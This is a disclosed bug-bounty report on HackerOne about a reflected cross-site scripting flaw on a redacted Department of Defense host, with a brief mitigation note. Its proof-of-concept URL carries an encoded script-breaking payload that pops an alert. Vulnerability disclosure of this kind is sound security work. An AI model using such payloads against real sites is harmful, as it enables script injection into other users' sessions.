---
title: "Reflected XSS on https://██████"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1154378"
url: https://hackerone.com/reports/1154378
severity: medium
state: closed
published: 2021-06-03
submitted: 2021-04-07
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS on https://██████

## Report Details
- **Report ID**: 1154378
- **URL**: https://hackerone.com/reports/1154378
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-04-07T09:32:45.984Z
- **Disclosed**: 2021-06-03T16:22:26.453Z

## Reporter
- **Username**: thiennv
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
**Description:**
Reflected XSS on https://███████

POC:
https://███/████=https://████████████/%3C/script%3E%3Cscript%3Ealert(origin)%3C/script%3E&██████
## References
███████

## Impact

Unauthenticated Reflected XSS

## System Host(s)
████████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
Step 1: Go to link: https://██████/████=https://███████████████/%3C/script%3E%3Cscript%3Ealert(origin)%3C/script%3E&████████

## Suggested Mitigation/Remediation Actions
Encoded output data



## Attachments
No attachments
